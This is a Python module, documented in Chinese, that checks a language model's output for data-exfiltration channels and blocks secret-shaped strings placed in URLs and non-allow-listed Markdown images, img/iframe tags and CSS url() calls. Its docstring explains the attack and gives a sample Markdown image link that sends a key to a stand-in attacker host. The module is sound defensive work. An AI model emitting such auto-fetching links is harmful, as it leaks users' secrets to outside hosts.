"""输出侧：堵住外带通道。

模型不需要"调用工具"也能把数据送出去——一个 Markdown 图片链接就够了：
`![](http://evil.example/?k=<密钥>)`，渲染时浏览器会替它发请求。

白名单只套在"会自动发请求"的构造上：Markdown 图片、`<img src>`、iframe、
CSS `url()`。裸链接不会自动发请求，不按域名拦；否则每篇带参考链接的回答
都会被整条拒绝。带密钥形状的裸链接仍然拦，因为它已经是敏感内容本身。
"""

from __future__ import annotations

import re

SECRET = [
    re.compile(r"sk-[A-Za-z0-9]{16,}"),
    re.compile(r"AKIA[0-9A-Z]{16}"),
    re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"),
]
URLISH = re.compile(r"(https?://[^\s)\]\"']+)")
AUTO_REQUEST = [
    re.compile(r"!\[[^\]]*\]\((https?://[^\s)]+)"),
    re.compile(r"<img[^>]+src=[\"'](https?://[^\s\"']+)", re.I),
    re.compile(r"<iframe[^>]+src=[\"'](https?://[^\s\"']+)", re.I),
    re.compile(r"url\((https?://[^\s)]+)", re.I),
]
ALLOWED_HOSTS = {"docs.internal", "api.internal"}


class Exfil(ValueError):
    """输出里出现了带敏感内容的可访问地址。"""


def check_output(text: str) -> None:
    if any(p.search(text) for p in SECRET):
        for url in URLISH.findall(text):
            raise Exfil(f"输出把敏感内容拼进了地址: {url[:48]}")
    for pattern in AUTO_REQUEST:
        for url in pattern.findall(text):
            host = url.split("/")[2]
            if host not in ALLOWED_HOSTS:
                raise Exfil(f"输出把内容拼进了自动请求: {url[:48]}")


def scan(text: str) -> list[str]:
    return [p.pattern for p in SECRET if p.search(text)]
